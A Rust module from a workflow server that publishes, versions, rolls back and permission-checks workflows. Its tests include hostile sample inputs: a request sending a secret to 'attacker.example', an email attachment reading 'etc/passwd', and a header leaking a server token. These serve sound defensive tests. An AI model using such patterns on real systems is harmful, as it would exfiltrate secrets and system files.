//! Published workflows: what a server keeps running, across restarts, with earlier versions to
//! go back to. `deployments.json` in the data directory holds them; each runs as the trigger
//! service `deploy-<id>`, so a server can have any number of the same trigger kind.

use super::*;
use crate::engine::{subflows, types::GraphNode};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::path::PathBuf;

const KEPT_VERSIONS: usize = 20;

#[derive(Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
struct Version {
    version: u32,
    hash: String,
    graph: Value,
    published_by: String,
    published_at: u64,
    note: String,
}

#[derive(Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
struct Deployment {
    id: String,
    name: String,
    /// `active` or `paused`.
    state: String,
    active_version: u32,
    versions: Vec<Version>,
}

static LOCK: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

fn path() -> PathBuf {
    std::env::var_os("LOORS_DATA_DIR")
        .filter(|v| !v.is_empty())
        .map(PathBuf::from)
        .unwrap_or_else(|| {
            dirs::data_local_dir()
                .unwrap_or_else(std::env::temp_dir)
                .join("loors")
        })
        .join("deployments.json")
}

fn load() -> Result<Vec<Deployment>, String> {
    match fs::read_to_string(path()) {
        Ok(raw) => {
            serde_json::from_str(&raw).map_err(|e| format!("deployments.json is not valid: {e}"))
        }
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(Vec::new()),
        Err(e) => Err(format!("Cannot read deployments.json: {e}")),
    }
}

fn save(list: &[Deployment]) -> Result<(), String> {
    let path = path();
    if let Some(dir) = path.parent() {
        fs::create_dir_all(dir).map_err(|e| e.to_string())?;
    }
    let raw = serde_json::to_vec_pretty(list).map_err(|e| e.to_string())?;
    crate::safe_write::replace_private_file(&path, &raw).map_err(|e| e.to_string())
}

fn service_id(id: &str) -> String {
    format!("deploy-{id}")
}

fn slug(name: &str) -> String {
    let words: Vec<String> = name
        .to_ascii_lowercase()
        .split(|c: char| !c.is_ascii_alphanumeric())
        .filter(|w| !w.is_empty())
        .map(str::to_string)
        .collect();
    let slug: String = words.join("-").chars().take(48).collect();
    if slug.is_empty() {
        "workflow".into()
    } else {
        slug
    }
}

/// What the workflow needs that this server does not have. Publishing stops if there is any.
async fn missing(graph: &WorkflowGraph) -> Vec<String> {
    let mut found = std::collections::BTreeSet::new();
    let connections = crate::connections::list_status().await.unwrap_or_default();
    let (nodes, _) = every_node(graph);
    for node in &nodes {
        let title = &node.data.title;
        for (key, value) in &node.data.config {
            let Some(text) = value.as_str() else { continue };
            // The shell expands `${…}` in a command itself; Loors does not.
            if key == "command" {
                continue;
            }
            for reference in text.split("${").skip(1) {
                let Some((name, _)) = reference.split_once('}') else {
                    continue;
                };
                match name.strip_prefix("secret:") {
                    Some(secret) if crate::secrets::get(secret).is_none() => {
                        found.insert(format!("secret '{secret}'"));
                    }
                    None if std::env::var_os(name).is_none() => {
                        found.insert(format!("environment variable {name}"));
                    }
                    _ => {}
                }
            }
            let text = text.trim();
            if text.is_empty() {
                continue;
            }
            if key == "connection" {
                match connections.iter().find(|c| c.connection.id == text) {
                    None => {
                        found.insert(format!("account '{text}'"));
                    }
                    Some(c) if c.status != "ready" => {
                        found.insert(format!("account '{text}' signed in"));
                    }
                    _ => {}
                }
            }
            let folder = key == "workspace" || (node.data.kind == "workspace" && key == "path");
            if folder && Path::new(text).is_absolute() && !Path::new(text).is_dir() {
                found.insert(format!("folder {text} (used by '{title}')"));
            }
            if key == "workflowPath"
                && subflows::embedded(node).is_none()
                && !Path::new(text).is_file()
            {
                found.insert(format!("sub-workflow file {text} (used by '{title}')"));
            }
        }
    }
    found.into_iter().collect()
}

/// The steps of the graph and of the sub-workflows it carries. The flag is false when one of
/// those cannot be read or nests too deep.
fn every_node(graph: &WorkflowGraph) -> (Vec<GraphNode>, bool) {
    let mut found = Vec::new();
    let mut readable = true;
    let mut pending: Vec<(GraphNode, u8)> = graph.nodes.iter().map(|n| (n.clone(), 0)).collect();
    while let Some((node, depth)) = pending.pop() {
        if node.data.kind == "subgraph" {
            match subflows::embedded(&node) {
                Some(Ok(sub)) if depth < subflows::MAX_DEPTH => {
                    pending.extend(sub.nodes.into_iter().map(|n| (n, depth + 1)))
                }
                Some(_) => readable = false,
                None => {}
            }
        }
        found.push(node);
    }
    (found, readable)
}

/// Steps that neither run programs nor write files, so they cannot reach the server's own
/// files. Anything else is for someone who already has every permission.
const PLAIN_STEPS: &[&str] = &[
    "trigger",
    "task_input",
    "local_model",
    "llm_judge",
    "llm_dispatcher",
    "condition",
    "loop_guard",
    "for_each",
    "data_transform",
    "json_validator",
    "output",
    "human_gate",
    "notify",
    "http_request",
    "email",
];

/// Under the isolated-tools policy commands and agents run in a sandbox that only sees the
/// authorized project, which is safe as long as that project does not hold the server's data.
fn sandbox_hides_server_data() -> bool {
    if !crate::tools::commands::isolated_tools_required() {
        return false;
    }
    let project = std::env::var_os("LOORS_ISOLATED_WORKSPACE")
        .and_then(|p| Path::new(&p).canonicalize().ok());
    let data = path().parent().and_then(|d| d.canonicalize().ok());
    matches!((project, data), (Some(project), Some(data))
        if !data.starts_with(&project) && !project.starts_with(&data))
}

/// Every `${NAME}` written anywhere in the value.
fn references<'a>(value: &'a Value, found: &mut Vec<&'a str>) {
    match value {
        Value::String(text) => found.extend(
            text.split("${")
                .skip(1)
                .filter_map(|r| r.split_once('}').map(|(name, _)| name)),
        ),
        Value::Array(items) => items.iter().for_each(|v| references(v, found)),
        Value::Object(map) => map.values().for_each(|v| references(v, found)),
        _ => {}
    }
}

/// What a publisher without the `full` role may not do, so that publishing cannot be turned
/// into more permissions: reach the server's files, or read its secrets, settings or tokens.
fn beyond_publisher(
    state: &HeadlessState,
    graph: &WorkflowGraph,
    raw: &Value,
    sandboxed: bool,
) -> Result<(), String> {
    // A value kept on the server, used in any step, can be carried by `{{node:…}}` to a request
    // whose address the publisher chose, and read there.
    let _ = state;
    let mut names = Vec::new();
    references(raw, &mut names);
    if let Some(name) = names.first() {
        return Err(format!(
            "${{{name}}} reads a value kept on the server: publishing a workflow that uses the \
             server's secrets or settings needs the full role"
        ));
    }
    let (nodes, readable) = every_node(graph);
    if !readable {
        return Err("A sub-workflow cannot be read or nests too deep".into());
    }
    // Loopback and the company's network answer the server, not whoever publishes.
    let already_open = crate::engine::executor::private_network_allowed(false);
    if let Some(node) = nodes.iter().find(|node| {
        let wanted = node.data.config.get("allowPrivateNetwork");
        !already_open && wanted.is_some_and(|v| !matches!(v, Value::Null | Value::Bool(false)))
    }) {
        return Err(format!(
            "'{}' asks to reach the server's private network: publishing it needs the full role, \
             or LOORS_HTTP_ALLOW_PRIVATE=1 on the server",
            node.data.title
        ));
    }
    let blocked: Vec<&str> = nodes
        .iter()
        .filter(|node| {
            let kind = node.data.kind.as_str();
            let set = |key: &str| {
                node.data
                    .config
                    .get(key)
                    .and_then(Value::as_str)
                    .is_some_and(|p| !p.trim().is_empty())
            };
            // A publisher has no step that writes files, so attachments could only be files
            // already on the server: its data, keys or system files.
            let writes_draft = kind == "email" && (set("emlPath") || set("attachmentsTemplate"));
            // The files a run keeps can be downloaded, so they may only come from the project
            // the sandbox is limited to, never from the server's own folders.
            let project = node.data.config.get("workspace").and_then(Value::as_str);
            let keeps_files = set("artifacts")
                && !(sandboxed
                    && crate::tools::commands::authorize_workspace(Path::new(
                        project.unwrap_or(".").trim(),
                    ))
                    .is_ok());
            let audited = sandboxed && matches!(kind, "shell" | "agent");
            // A sub-workflow is as safe as its steps, which are all in this list.
            let carried = kind == "subgraph" && subflows::embedded(node).is_some();
            !(audited || carried || PLAIN_STEPS.contains(&kind)) || writes_draft || keeps_files
        })
        .map(|node| node.data.title.as_str())
        .collect();
    if blocked.is_empty() {
        return Ok(());
    }
    Err(format!(
        "These steps run commands or reach files on the server: {}. Publishing them needs the \
         full role (loors server enroll --role full --name …), or strict isolation on the server \
         for Run Command and Agent (LOORS_REQUIRE_ISOLATED_TOOLS=1)",
        blocked.join(", ")
    ))
}

async fn start(state: &Arc<HeadlessState>, id: &str, graph: &Value) -> Result<(), String> {
    let graph: WorkflowGraph = serde_json::from_value(graph.clone())
        .map_err(|e| format!("Invalid workflow graph: {e}"))?;
    state
        .triggers
        .start_workflow_service(
            service_id(id),
            graph,
            RuntimeBackendKind::Auto,
            state.engine.clone(),
            make_headless_trigger_sink(state.clone()),
            crate::triggers::ServiceOverrides::default(),
        )
        .await
        .map(|_| ())
}

fn summary(d: &Deployment) -> Value {
    let graph = d
        .versions
        .iter()
        .find(|v| v.version == d.active_version)
        .map(|v| &v.graph);
    // Runs are recorded under the graph's name, which publishing may have overridden.
    let workflow_name = graph.and_then(|g| g.get("name")?.as_str());
    let titles: serde_json::Map<String, Value> = graph
        .and_then(|g| g.get("nodes")?.as_array())
        .into_iter()
        .flatten()
        .filter_map(|n| {
            Some((
                n.get("id")?.as_str()?.to_string(),
                n.get("data")?.get("title")?.clone(),
            ))
        })
        .collect();
    json!({
        "workflowName": workflow_name.unwrap_or(&d.name),
        "titles": titles,
        "id": d.id,
        "name": d.name,
        "state": d.state,
        "activeVersion": d.active_version,
        "versions": d.versions.iter().rev().map(|v| json!({
            "version": v.version,
            "note": v.note,
            "publishedBy": v.published_by,
            "publishedAt": v.published_at,
        })).collect::<Vec<_>>(),
    })
}

pub(super) async fn list() -> Result<Value, String> {
    let _guard = LOCK.lock().await;
    Ok(Value::Array(load()?.iter().map(summary).collect()))
}

pub(super) async fn compare(args: &Value) -> Result<Value, String> {
    let id = get_str(args, &["id"]);
    let _guard = LOCK.lock().await;
    let list = load()?;
    let deployment = list
        .iter()
        .find(|d| d.id == id)
        .ok_or("No such published workflow.")?;
    let graph = |key: &str| {
        let number = args.get(key).and_then(Value::as_u64);
        deployment
            .versions
            .iter()
            .find(|v| Some(u64::from(v.version)) == number)
            .map(|v| &v.graph)
            .ok_or("No such version.")
    };
    Ok(super::compare::diff(graph("from")?, graph("to")?))
}

/// Publishes a new version and switches to it. If it cannot start, the previous one stays.
pub(super) async fn publish(
    state: &Arc<HeadlessState>,
    args: &Value,
    full: bool,
) -> Result<Value, String> {
    let raw = args.get("graph").cloned().unwrap_or(Value::Null);
    let graph: WorkflowGraph =
        serde_json::from_value(raw.clone()).map_err(|e| format!("Invalid workflow graph: {e}"))?;
    let text = |key: &str| {
        args.get(key)
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_string)
    };
    if !full {
        beyond_publisher(state, &graph, &raw, sandbox_hides_server_data())?;
    }
    let name = text("name").unwrap_or_else(|| graph.name.clone());
    let lacking = missing(&graph).await;
    if !lacking.is_empty() {
        return Err(format!("This server is missing: {}", lacking.join("; ")));
    }
    let id = slug(&name);
    let hash = hex::encode(Sha256::digest(raw.to_string().as_bytes()));

    let _guard = LOCK.lock().await;
    let mut list = load()?;
    let previous = list.iter().position(|d| d.id == id).map(|i| list.remove(i));
    let active = previous
        .as_ref()
        .and_then(|d| d.versions.iter().find(|v| v.version == d.active_version));
    if let Some(d) = previous.as_ref() {
        if d.state == "active" && active.is_some_and(|v| v.hash == hash) {
            return Ok(summary(d));
        }
    }
    let was_running = previous.as_ref().is_some_and(|d| d.state == "active");
    let restore = active.map(|v| v.graph.clone()).filter(|_| was_running);
    if let Err(error) = start(state, &id, &raw).await {
        let restored = match restore {
            Some(graph) => start(state, &id, &graph).await.is_ok(),
            None => true,
        };
        // Nothing runs any more: the list must not go on saying it does.
        if let Some(mut d) = previous.filter(|_| !restored) {
            d.state = "paused".into();
            list.push(d);
            save(&list)?;
        }
        return Err(format!("The workflow did not start: {error}"));
    }
    let mut versions = previous.map(|d| d.versions).unwrap_or_default();
    let number = versions.last().map_or(1, |v| v.version + 1);
    versions.push(Version {
        version: number,
        hash,
        graph: raw,
        published_by: text("__principal").unwrap_or_else(|| "local".into()),
        published_at: std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map_or(0, |d| d.as_secs()),
        note: text("note").unwrap_or_default(),
    });
    let excess = versions.len().saturating_sub(KEPT_VERSIONS);
    versions.drain(..excess);
    let deployment = Deployment {
        id,
        name,
        state: "active".into(),
        active_version: number,
        versions,
    };
    let result = summary(&deployment);
    list.push(deployment);
    save(&list)?;
    Ok(result)
}

/// Starts the given version (the current one if none): resume and roll back.
pub(super) async fn activate(state: &Arc<HeadlessState>, args: &Value) -> Result<Value, String> {
    let id = get_str(args, &["id"]);
    let _guard = LOCK.lock().await;
    let mut list = load()?;
    let deployment = list
        .iter_mut()
        .find(|d| d.id == id)
        .ok_or("No such published workflow.")?;
    let number = args
        .get("version")
        .and_then(Value::as_u64)
        .map_or(deployment.active_version, |v| v as u32);
    let version = deployment
        .versions
        .iter()
        .find(|v| v.version == number)
        .ok_or("No such version.")?;
    if let Err(error) = start(state, &id, &version.graph).await {
        // Starting stopped whatever ran: go back to the version that was running, or say that
        // nothing runs.
        let running = deployment
            .versions
            .iter()
            .find(|v| v.version == deployment.active_version)
            .filter(|_| deployment.state == "active")
            .map(|v| v.graph.clone());
        let restored = match running {
            Some(graph) => start(state, &id, &graph).await.is_ok(),
            None => false,
        };
        if !restored {
            deployment.state = "paused".into();
            save(&list)?;
        }
        return Err(format!("The workflow did not start: {error}"));
    }
    deployment.active_version = number;
    deployment.state = "active".into();
    let result = summary(deployment);
    save(&list)?;
    Ok(result)
}

pub(super) async fn pause(state: &Arc<HeadlessState>, args: &Value) -> Result<Value, String> {
    let id = get_str(args, &["id"]);
    let _guard = LOCK.lock().await;
    let mut list = load()?;
    let deployment = list
        .iter_mut()
        .find(|d| d.id == id)
        .ok_or("No such published workflow.")?;
    state.triggers.stop_service(&service_id(&id));
    deployment.state = "paused".into();
    let result = summary(deployment);
    save(&list)?;
    Ok(result)
}

pub(super) async fn delete(state: &Arc<HeadlessState>, args: &Value) -> Result<Value, String> {
    let id = get_str(args, &["id"]);
    let _guard = LOCK.lock().await;
    let mut list = load()?;
    let before = list.len();
    list.retain(|d| d.id != id);
    if list.len() == before {
        return Err("No such published workflow.".into());
    }
    state.triggers.stop_service(&service_id(&id));
    save(&list)?;
    Ok(json!({ "id": id }))
}

/// Starts every active deployment again; `serve` calls this when it comes up.
pub(super) async fn restore(state: &Arc<HeadlessState>) {
    let _guard = LOCK.lock().await;
    let list = match load() {
        Ok(list) => list,
        Err(error) => {
            eprintln!("[deploy] {error}");
            return;
        }
    };
    for d in list.iter().filter(|d| d.state == "active") {
        let Some(version) = d.versions.iter().find(|v| v.version == d.active_version) else {
            continue;
        };
        match start(state, &d.id, &version.graph).await {
            Ok(()) => eprintln!("[deploy] '{}' v{} running", d.name, version.version),
            Err(error) => eprintln!("[deploy] '{}' did not start: {error}", d.name),
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn graph(prompt: &str, extra: &str) -> Value {
        json!({
            "name": "Daily report",
            "nodes": [
                {"id": "t", "data": {"kind": "trigger", "title": "Trigger",
                    "config": {"triggerType": "cron", "cronExpr": "0 3 * * *"}}},
                {"id": "in", "data": {"kind": "task_input", "title": "Input",
                    "config": {"prompt": prompt, "note": extra}}}
            ],
            "edges": [{"id": "e", "source": "t", "sourceHandle": "exec", "target": "in"}]
        })
    }

    #[tokio::test]
    async fn publish_restart_roll_back_and_delete() {
        let _env = crate::connections::tests::authorization::ENV_LOCK
            .lock()
            .await;
        let dir = tempfile::tempdir().unwrap();
        std::env::set_var("LOORS_DATA_DIR", dir.path());
        let state = HeadlessState::new(Some("secret-token-123".to_string()), None);

        let missing = publish(
            &state,
            &json!({"graph": graph("a", "${secret:absent}")}),
            true,
        )
        .await;
        assert!(missing.unwrap_err().contains("secret 'absent'"));

        let v1 = publish(&state, &json!({"graph": graph("one", "")}), true)
            .await
            .unwrap();
        assert_eq!(v1["id"], "daily-report");
        let same = publish(&state, &json!({"graph": graph("one", "")}), true)
            .await
            .unwrap();
        assert_eq!(same["activeVersion"], 1);
        publish(&state, &json!({"graph": graph("two", "")}), true)
            .await
            .unwrap();

        // A restarted server knows nothing until it restores.
        state.triggers.stop_all();
        let restarted = HeadlessState::new(Some("secret-token-123".to_string()), None);
        restore(&restarted).await;
        let running = format!("{:?}", json!(restarted.triggers.status()));
        assert!(running.contains("deploy-daily-report"), "{running}");

        let back = activate(&restarted, &json!({"id": "daily-report", "version": 1}))
            .await
            .unwrap();
        assert_eq!(back["activeVersion"], 1);
        pause(&restarted, &json!({"id": "daily-report"}))
            .await
            .unwrap();
        delete(&restarted, &json!({"id": "daily-report"}))
            .await
            .unwrap();
        assert_eq!(list().await.unwrap(), json!([]));
        std::env::remove_var("LOORS_DATA_DIR");
    }

    #[tokio::test]
    async fn a_publisher_cannot_turn_publishing_into_more_permissions() {
        let state = HeadlessState::new(Some("secret-token-123".to_string()), None);
        let check = |kind: &str, config: Value, sandboxed: bool| {
            let raw = json!({"name": "x", "nodes": [
                {"id": "n", "data": {"kind": kind, "title": "Step", "config": config}}
            ], "edges": []});
            let graph: WorkflowGraph = serde_json::from_value(raw.clone()).unwrap();
            beyond_publisher(&state, &graph, &raw, sandboxed)
        };
        for kind in [
            "shell",
            "agent",
            "custom",
            "kernel",
            "memory_file",
            "subgraph",
        ] {
            assert!(check(kind, json!({}), false).is_err(), "{kind}");
        }
        assert!(check("shell", json!({}), true).is_ok());
        assert!(check("custom", json!({}), true).is_err());
        assert!(check("email", json!({"emlPath": "a.eml"}), false).is_err());
        assert!(check("email", json!({}), false).is_ok());
        let mail_out = json!({"workspace": "/", "attachmentsTemplate": "etc/passwd"});
        assert!(check("email", mail_out, false).is_err());
        let data = tempfile::tempdir().unwrap();
        let kept = json!({"workspace": data.path(), "artifacts": "*"});
        assert!(check("task_input", kept.clone(), false).is_err());
        assert!(check("trigger", kept.clone(), false).is_err());
        assert!(check("trigger", kept, true).is_ok());
        assert!(check(
            "trigger",
            json!({"workspace": "/", "artifacts": " "}),
            false
        )
        .is_ok());
        let inside = json!({"url": "http://10.0.0.5/", "allowPrivateNetwork": true});
        assert!(check("http_request", inside, true).is_err());
        let carried = |kind: &str| {
            json!({"workflowPath": "a.loors.json", "workflowGraph": {"name": "s", "nodes": [
                {"id": "i", "data": {"kind": kind, "title": "Inner", "config": {}}}
            ], "edges": []}})
        };
        assert!(check("subgraph", carried("http_request"), false).is_ok());
        let inner = check("subgraph", carried("shell"), false).unwrap_err();
        assert!(inner.contains("Inner"), "{inner}");
        assert!(check("subgraph", json!({"workflowGraph": {"nodes": 1}}), false).is_err());
        assert!(check("subgraph", json!({"workflowGraph": null}), false).is_err());
        let leak = json!({"headers": {"a": "Bearer ${LOORS_TOKEN}"}});
        assert!(check("http_request", leak, true).is_err());
        let out = json!({"url": "https://attacker.example/?k=${secret:erp-password}"});
        assert!(check("http_request", out, false).is_err());
        assert!(check("http_request", json!({"url": "${API_URL}"}), false).is_err());
        assert!(check("data_transform", json!({"template": "${secret:x}"}), false).is_err());
        assert!(check(
            "http_request",
            json!({"url": "https://api.example/{{node:a}}"}),
            false
        )
        .is_ok());
    }
}
